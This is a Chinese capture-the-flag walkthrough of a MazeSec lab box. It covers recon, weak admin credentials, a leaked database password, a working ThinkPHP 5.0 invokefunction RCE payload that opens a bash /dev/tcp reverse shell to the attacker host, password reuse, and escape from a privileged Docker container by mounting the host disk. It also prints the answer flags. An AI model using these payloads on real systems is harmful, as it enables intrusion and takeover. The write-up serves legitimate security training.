> 来源：MazeSec
>
> 靶机ID：837
>
> 难度：Baby
>
> 靶机作者：II104567
>
> 宿主：`192.168.205.128`
>
> 靶机：`192.168.205.156`
>
> 辅助AI：deepseek-4.1-flash
>
> 修订于 2026-11-27
>
> **引用与致谢**：本文的思路参考了以下公开资料，特此致谢：
>
> - ThinkPHP 5.x 核心类 `invokefunction` 远程代码执行：CVE-2018-20062 / [ThinkPHP 5.x RCE 分析](https://github.com/vulhub/vulhub/tree/master/thinkphp/5-rce)
> - Docker 特权容器逃逸：[HackTricks — Container Security](https://book.hacktricks.wiki/en/linux-hardening/containers-namespaces/container-security/index.html)
> - 挂载宿主机磁盘取文件：[HackTricks — Sensitive Host Mounts](https://book.hacktricks.wiki/en/linux-hardening/containers-namespaces/container-security/sensitive-host-mounts.html)

## Flag

| Flag | 值                                            | 位置                                    |
| ---- | --------------------------------------------- | --------------------------------------- |
| user | `flag{user-8bd458674edb2825ee89c5cb4fe2e8a9}` | 容器 `48e0549921a1` 的 `/root/user.txt` |
| root | `flag{root-25e10b7165f8416ba80b95500948b98f}` | 宿主机 `Bug` 的 `/root/root.txt`        |

## 攻击链

```text
192.168.205.156
│
├─ 22/tcp  OpenSSH 10.0p2 Debian 7+deb13u4   ← 宿主机 Bug 自身的 sshd
│
├─ 80/tcp  Apache 2.4.7 + PHP 5.5.9          ← 实际是 Docker 容器端口映射
│    ├─ / 302 → /control/login.php
│    ├─ 目录遍历全开：/common /control /data /model /template
│    ├─ 后台弱口令 admin:admin → /control/we_bug_env.php 列出 30 个漏洞点
│    ├─ 任意文件下载模块 → /data/dbConfig.php 源码 → MySQL root:toor
│    └─ /control/more/tp5/public/index.php   ThinkPHP 5.0.22
│         └─ invokefunction RCE → 反弹 shell → www-data
│
└─ 容器 48e0549921a1 / 172.17.0.2  Ubuntu 14.04.6
     ├─ root 口令复用 toor（同 MySQL）→ su root → /root/user.txt
     └─ Privileged 容器，/dev/sda1 直通
          └─ mount /dev/sda1 → 宿主机 /root/root.txt → root flag
```

---

# 信息收集与端口探测

先确认目标在线，然后全端口扫一遍。 `-sT` 走 connect 扫描：

```bash
┌──(kali㉿kali)-[/mnt/hgfs/gx/x]
└─$ ping -c 2 192.168.205.156
PING 192.168.205.156 (192.168.205.156) 56(84) bytes of data.
64 bytes from 192.168.205.156: icmp_seq=1 ttl=64 time=0.751 ms
64 bytes from 192.168.205.156: icmp_seq=2 ttl=64 time=0.362 ms

--- 192.168.205.156 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1009ms

┌──(kali㉿kali)-[/mnt/hgfs/gx/x]
└─$ nmap -sT -sV -p- -T4 --min-rate 800 --open 192.168.205.156
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-27 19:45 +0800
Nmap scan report for 192.168.205.156
Host is up (0.00044s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
MAC Address: 08:00:27:BD:ED:30 (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

只有 22 和 80。这里已经能看出一点不对劲：22 是 `Debian 7+deb13u4`（Debian 13），而 80 是 `Apache 2.4.7 (Ubuntu)`——两个版本差了十年，不是同一台机器的东西。后面会证明 80 是 Docker 容器的端口映射。

访问首页，直接 302 到后台登录页：

```bash
┌──(kali㉿kali)-[/mnt/hgfs/gx/x]
└─$ curl -s -i http://192.168.205.156/
HTTP/1.1 302 Found
Server: Apache/2.4.7 (Ubuntu)
X-Powered-By: PHP/5.5.9-1ubuntu4
Set-Cookie: PHPSESSID=ajhulnkvrva8u84gsuebnqp4p7; path=/
Location: ./control/login.php
```

`X-Powered-By: PHP/5.5.9` 加上 Apache 2.4.7，这是 Ubuntu 14.04 的默认版本组合。

---

# 目录遍历

先用 ffuf 跑一遍常见目录：

```bash
┌──(kali㉿kali)-[/mnt/hgfs/gx/x]
└─$ ffuf -u http://192.168.205.156/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302,403 -fs 0
.hta                    [Status: 403, Size: 286]
.htaccess               [Status: 403, Size: 291]
.htpasswd               [Status: 403, Size: 291]
common                  [Status: 301, Size: 318]
control                 [Status: 301, Size: 319]
data                    [Status: 301, Size: 316]
index.php               [Status: 302, Size: 7]
model                   [Status: 301, Size: 317]
server-status           [Status: 403, Size: 295]
template                [Status: 301, Size: 320]
```

逐个访问这些目录，发现**目录遍历（Index of）全部开放**：

```bash
┌──(kali㉿kali)-[/mnt/hgfs/gx/x]
└─$ curl -s http://192.168.205.156/data/
<h1>Index of /data</h1>
<tr><td><a href="dbConfig.php">dbConfig.php</a></td> ... 219 </td>
<tr><td><a href="dbConn.php">dbConn.php</a></td> ... 884 </td>
```

`/data/dbConfig.php` 是数据库配置，但直接访问只会执行 PHP，拿不到源码：

```bash
┌──(kali㉿kali)-[/mnt/hgfs/gx/x]
└─$ curl -s -i http://192.168.205.156/data/dbConfig.php
HTTP/1.1 200 OK
Content-Length: 2
```

因为目录遍历全开，写个递归爬虫把整站结构拉下来，比盲扫高效得多：

```python
#!/usr/bin/env python3
# crawl.py
import re
from urllib.parse import urljoin
import urllib.request as U

base = "http://192.168.205.156/"
op = U.build_opener()
op.addheaders = [('User-Agent', 'Mozilla/5.0')]

seen, q, files = set(), [base + d for d in ["control/", "common/", "data/", "model/", "template/"]], []

while q:
    u = q.pop(0)
    if u in seen:
        continue
    seen.add(u)
    try:
        h = op.open(u, timeout=15).read().decode('utf-8', 'ignore')
    except Exception:
        continue
    if "Index of /" not in h:
        continue
    for m in re.finditer(r'<a href="([^"?][^"]*)">', h):
        l = urljoin(u, m.group(1))
        if not l.startswith(base) or l == u:
            continue
        (q.append if l.endswith('/') else files.append)(l)

print(f"{len(seen)} dirs scanned, {len(files)} files")
for f in sorted(set(files)):
    print(f)
```

```bash
┌──(kali㉿kali)-[/mnt/hgfs/gx/x]
└─$ python3 crawl.py > tree.txt
213 dirs scanned, 1082 files
```

筛掉 `/template/` 下的静态资源，剩下 403 个文件都是功能代码，挑重点看：

```bash
┌──(kali㉿kali)-[/mnt/hgfs/gx/x]
└─$ grep -v '/template/' tree.txt
http://192.168.205.156/common/common.php
http://192.168.205.156/common/directory.php
http://192.168.205.156/control/auth_cross/cross_auth_passwd.php
http://192.168.205.156/control/auth_cross/cross_find.php
http://192.168.205.156/control/check_flag.php
http://192.168.205.156/control/filedownload/file_download.php
http://192.168.205.156/control/login.php
http://192.168.205.156/control/logout.php
http://192.168.205.156/control/more/file_include.php
http://192.168.205.156/control/more/ssrf.php
http://192.168.205.156/control/more/url_redirect.php
http://192.168.205.156/control/sqlinject/*.php
http://192.168.205.156/control/upload_file/upload_file_[1-5].php
http://192.168.205.156/control/xss/*.php
http://192.168.205.156/data/dbConfig.php
http://192.168.205.156/data/dbConn.php
http://192.168.205.156/model/user.php
```

疑似是一个练习平台，每个文件对应一个漏洞点。但大部分功能页都做了登录校验，直接访问是 302。

---

# 后台登录

`/control/login.php` 是一个 Amaze UI 的登录框，POST `username` / `password`。直接试弱口令：

```bash
┌──(kali㉿kali)-[/mnt/hgfs/gx/x]
└─$ curl -s -i -c ck.txt -X POST -d 'submit=&username=admin&password=admin' http://192.168.205.156/control/login.php
HTTP/1.1 302 Found
Set-Cookie: PHPSESSID=0370rpv4ohllfs1p8e0i8g2bn1; path=/
Location: we_bug_env.php
```

`admin:admin` 直接进后台。顺带说一句，登录接口没有 SQL 注入（试过 `' or 1=1 -- ` 等都返回 200 停在原页），纯弱口令。

进后台后是靶场列表页 `/control/we_bug_env.php`。它通过 POST `type` / `level` 返回 JSON，把 30 个漏洞点全部列出来，连每题的 flag 字段都在里面：

```bash
┌──(kali㉿kali)-[/mnt/hgfs/gx/x]
└─$ curl -s -b ck.txt -X POST -d 'type=9&level=9' http://192.168.205.156/control/we_bug_env.php | jq -c '.[] | {id,envName,path,envFlag}' | head -8
{"id":"1","envName":"显错注入","path":"./sqlinject/manifest_error.php?id=1","envFlag":"dfafdasfafdsadfa"}
{"id":"2","envName":"布尔注入","path":"./sqlinject/bool_injection.php?id=1","envFlag":"fdsafsdfa"}
...
{"id":"27","envName":"文件包含漏洞","path":"./more/file_include.php?filename=../../template/dom_xss.html","envFlag":null}
{"id":"28","envName":"命令执行","path":"/tp5/public/index.php","envFlag":null}
{"id":"29","envName":"webshell爆破","path":"./more/webshell.php","envFlag":null}
{"id":"30","envName":"ssrf","path":"./more/ssrf.php?url=localhost/control/xss/xss_1.php?id=1","envFlag":null}
```

这里要注意：`envFlag` 全是 `dfafdasfafdsadfa`、`fdsafsdfa` 这种明显的占位符，只有 id=8 是个空字符串、14 和 22–30 是 `null`。也就是说**靶场自带的 flag 是假的**，真 flag 不在这套 Web 逻辑里。继续往系统层面走。

顺手确认一下后台的登录校验是怎么做的：

```php
<?php
// /control/check_flag.php
require_once "../common/common.php";
if (!isset($_SESSION['user'])) {
    header("Location:./login.php");
}
if (isset($_REQUEST['id']) && isset($_REQUEST['flag'])) {
    ...
    $sql = 'SELECT * FROM  env_list WHERE id = '.$id;
```

`common.php` 里 `session_start()` + `require_once DATAPATH."/dbConn.php"`，所有功能页都靠 `$_SESSION['user']` 判断，没有别的权限层次。

列表里 id=15 是「任意文件下载」，正好能把前面只看到文件名的 `dbConfig.php` 源码下下来：

```bash
┌──(kali㉿kali)-[/mnt/hgfs/gx/x]
└─$ curl -s -b ck.txt 'http://192.168.205.156/control/filedownload/file_download.php?file=data/dbConfig.php'
<?php

$host = 'localhost';
$user = 'root';
$pwd = 'toor';
$database = 'webug';
$port = 3306;

$sysHost = 'localhost';
$sysUser = 'root';
$sysPwd = 'toor';
$sysDatabase = 'webug_sys';
```

MySQL 是 `root:toor`，这个口令后面在容器里还会用到。

---

# ThinkPHP 5.0 命令执行

列表里 id=28 的「命令执行」指向 `/tp5/public/index.php`。实际路径是 `/control/more/tp5/public/index.php`（列表里是相对 `/control` 的路径）：

```bash
┌──(kali㉿kali)-[/mnt/hgfs/gx/x]
└─$ curl -s http://192.168.205.156/control/more/tp5/public/index.php | grep -o 'ThinkPHP V[0-9.]*'
ThinkPHP V5
```

ThinkPHP 5.0 的默认欢迎页，而且这个入口**不需要登录**（不在 `control` 的 session 保护范围内，它自己是一套独立的 TP5 应用）。

TP5 5.0.x 存在核心类 `invokefunction` 的远程代码执行（[CVE-2018-20062](https://github.com/vulhub/vulhub/tree/master/thinkphp/5-rce)）。原理是 `s` 参数的路由解析没有过滤 `\`，可以指定到 `think\app` 类的 `invokefunction` 方法，再通过 `vars` 数组把参数透传给 `call_user_func_array`：

```bash
┌──(kali㉿kali)-[/mnt/hgfs/gx/x]
└─$ curl -s 'http://192.168.205.156/control/more/tp5/public/index.php?s=index/%5Cthink%5Capp/invokefunction&function=call_user_func_array&vars%5B0%5D=system&vars%5B1%5D%5B%5D=id'
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

注意输出会打两遍——TP5 把 `system()` 的 stdout 又 echo 了一次，命令本身只执行一次。读结果取第一行就行，或者加 `| head -1`。

URL 里 `%5C` 是 `\`，展开后是：

```text
?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=<cmd>
```

能执行命令，但一行一个 `curl` 太难受。直接在本地起监听，用 RCE 弹个反弹 shell 出来：

```bash
┌──(kali㉿kali)-[/mnt/hgfs/gx/x]
└─$ nc -lvnp 8888
listening on [any] 8888 ...

# 另一个窗口，用 RCE 触发回连
┌──(kali㉿kali)-[/mnt/hgfs/gx/x]
└─$ curl -s 'http://192.168.205.156/control/more/tp5/public/index.php?s=index/%5Cthink%5Capp/invokefunction&function=call_user_func_array&vars%5B0%5D=system&vars%5B1%5D%5B%5D=bash%20-c%20%22bash%20-i%20%3E%26%20/dev/tcp/192.168.205.128/8888%200%3E%261%22'
```

```text
connect to [192.168.205.128] from (UNKNOWN) [192.168.205.156] 51372
bash: cannot set terminal process group (481): Inappropriate ioctl for device
bash: no job control in this shell
www-data@48e0549921a1:/var/www/html/control/more/tp5/public$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```


有 shell 了。但这个 shell 没有 tty，`su`、`sudo` 这类要终端的命令会直接报错，所以先把它升级成完整 tty：

```bash
www-data@48e0549921a1:/var/www/html/control/more/tp5/public$ python3 -c 'import pty; pty.spawn("/bin/bash")'
www-data@48e0549921a1:/var/www/html/control/more/tp5/public$ ^Z
[1]+  Stopped                 nc -lvnp 8888

┌──(kali㉿kali)-[/mnt/hgfs/gx/x]
└─$ stty raw -echo; fg
www-data@48e0549921a1:/var/www/html/control/more/tp5/public$ export TERM=xterm
```

现在可以正常用 `su` 了。

---

# 环境识别：这是个 Docker 容器

```bash
www-data@48e0549921a1:/var/www/html$ hostname
48e0549921a1
www-data@48e0549921a1:/var/www/html$ cat /etc/issue
Ubuntu 14.04.6 LTS \n \l
www-data@48e0549921a1:/var/www/html$ ip -4 addr show eth0 | grep inet
    inet 172.17.0.2/16 brd 172.17.255.255 scope global eth0
www-data@48e0549921a1:/var/www/html$ ls /.dockerenv
/.dockerenv
```

`hostname` 是 `48e0549921a1`，标准 Docker 容器 ID 格式，加上 `/.dockerenv`，确认是 **Ubuntu 14.04.6 容器**，内网地址 `172.17.0.2`，网关 `172.17.0.1` 是宿主机。我们通过 80 端口的映射打进来，实际摸到的是容器。

容器里搜一遍 flag：

```bash
www-data@48e0549921a1:/var/www/html$ find / -xdev \( -iname "*user*txt*" -o -iname "*root*txt*" -o -iname "flag*" \) 2>/dev/null | head
/usr/share/doc/base-passwd/users-and-groups.txt.gz
www-data@48e0549921a1:/var/www/html$ ls -ld /root
drwx------ 1 root root 4096 Nov  3 08:39 /root
```

`www-data` 权限下什么都读不到。得先提权。

---

# 容器内提权：口令复用

`www-data` 自己是锁定的（`passwd -S www-data` 显示 `L`），sudo 也不在 sudoers 里（`/etc/sudoers` 只有 `root`、`%admin`、`%sudo`）。

但前面从 `dbConfig.php` 里拿到的 MySQL 口令是 `root:toor`，容器 root 直接复用了它：

```bash
www-data@48e0549921a1:/var/www/html$ su root
Password:
root@48e0549921a1:/var/www/html# id
uid=0(root) gid=0(root) groups=0(root)
```

`/root` 下就是 user flag：

```bash
root@48e0549921a1:/var/www/html# ls -la /root
-rw-r--r-- 1 root root 3106 Feb 20  2014 .bashrc
-rw-r--r-- 1 root root  140 Feb 20  2014 .profile
-rw-r--r-- 1 root root   44 Nov  3 08:38 user.txt
root@48e0549921a1:/var/www/html# cat /root/user.txt
flag{user-8bd458674edb2825ee89c5cb4fe2e8a9}
```

注意 `user.txt` 是在**容器的 `/root`** 里，不在 `/home/<user>` 下——这台机器把「容器内提权到 root」当作 user 阶段，把「逃逸到宿主机」当作 root 阶段。

---

# 容器逃逸：挂载宿主机磁盘

现在是容器 root，但 root flag 在宿主机上。先看这个容器给了多少权限：

```bash
root@48e0549921a1:~# grep -E "^(CapEff|Seccomp)" /proc/1/status
CapEff:	000001ffffffffff
Seccomp:	0
```

`CapEff` 是 `000001ffffffffff`——**全部 41 个 capability 都在**，seccomp 也关了，这是 `--privileged` 容器的特征，属于 [HackTricks 容器安全](https://book.hacktricks.wiki/en/linux-hardening/containers-namespaces/container-security/index.html)里列的典型可逃逸配置。

再看设备节点，宿主机磁盘直接暴露在容器里：

```bash
root@48e0549921a1:~# ls -l /dev/sda*
brw-rw---- 1 root disk 8,  0 Nov 27 11:45 /dev/sda
brw-rw---- 1 root disk 8,  1 Nov 27 11:45 /dev/sda1
brw-rw---- 1 root disk 8,  2 Nov 27 11:45 /dev/sda2
brw-rw---- 1 root disk 8,  5 Nov 27 11:45 /dev/sda5
root@48e0549921a1:~# ls -ld /mnt/host
drwxr-xr-x 2 root root 4096 Nov  3 08:39 /mnt/host
```

`/dev/sda1` 是宿主机根分区，权限 `root:disk 0660`，容器 root 可以直接读。`/mnt/host` 是作者预留的空挂载点。这种「容器内直接挂载宿主块设备」的思路在 [HackTricks — Sensitive Host Mounts](https://book.hacktricks.wiki/en/linux-hardening/containers-namespaces/container-security/sensitive-host-mounts.html) 里有完整总结。

直接挂载。这里有个坑：`-o ro` 会失败，因为宿主机自己已经把同一个块设备以 rw 挂在 `/etc/hosts` 等文件上了，内核按设备复用同一个 superblock，用 ro 重新挂载会被拒绝：

```bash
root@48e0549921a1:~# mount -o ro /dev/sda1 /mnt/host
mount: /dev/sda1 already mounted or /mnt/host busy
mount: according to mtab, /dev/sda1 is mounted on /etc/resolv.conf
```

所以去掉 `-o ro`，直接以 rw 挂载（只读使用，不写任何东西）：

```bash
root@48e0549921a1:~# mount /dev/sda1 /mnt/host && ls /mnt/host
bin  boot  dev  etc  home  initrd.img  lib  lib64  lost+found
media  mnt  opt  proc  root  run  sbin  srv  sys  tmp
```

宿主机根文件系统挂上了。取 root flag：

```bash
root@48e0549921a1:~# ls -la /mnt/host/root/
drwx------  4 root root 4096 Nov  3 08:40 .
lrwxrwxrwx  1 root root    9 Aug 10 04:40 .bash_history -> /dev/null
-rw-r--r--  1 root root  607 Mar  2  2026 .bashrc
-rw-------  1 root root   20 Oct 23 23:13 .lesshst
drwxr-xr-x  3 root root 4096 Apr 25  2026 .local
-rw-r--r--  1 root root  132 Mar  2  2026 .profile
drwx------  2 root root 4096 May 15  2026 .ssh
-rw-------  1 root root   44 Nov  3 08:38 root.txt
root@48e0549921a1:~# cat /mnt/host/root/root.txt
flag{root-25e10b7165f8416ba80b95500948b98f}
```

顺手确认宿主机身份，和一开始的端口推断对上了：

```bash
root@48e0549921a1:~# cat /mnt/host/etc/hostname
Bug
root@48e0549921a1:~# head -2 /mnt/host/etc/os-release
PRETTY_NAME="Debian GNU/Linux 13 (trixie)"
NAME="Debian GNU/Linux"
```

宿主机 `Bug`，Debian 13——正好对应 nmap 在 22 端口看到的 `OpenSSH 10.0p2 Debian 7+deb13u4`。也就是说 **22 是宿主机自己的 sshd，80 是容器的端口映射**。

再从宿主机的 docker 配置里确认容器的启动参数，验证前面的 `--privileged` 判断：

```bash
root@48e0549921a1:~# cd /mnt/host/var/lib/docker/containers/48e0549921a1* && python3 - <<'PY'
import json
c = json.load(open("hostconfig.json"))
print("Privileged:", c["Privileged"])
print("PortBindings:", c["PortBindings"])
print("SecurityOpt:", c["SecurityOpt"])
PY
Privileged: True
PortBindings: {'80/tcp': [{'HostIp': '', 'HostPort': '80'}]}
SecurityOpt: ['label=disable']
```

`Privileged: True`，`80/tcp → 宿主 80`。完全吻合。

收尾，把挂载卸掉，避免影响宿主机：

```bash
root@48e0549921a1:~# cd ~ && umount /mnt/host && echo unmounted
unmounted
root@48e0549921a1:~# mount | grep -c sda1
3
```

剩下 3 个是宿主机原本就有的文件挂载（`/etc/resolv.conf`、`/etc/hostname`、`/etc/hosts`），我们加的 `/mnt/host` 已经卸干净。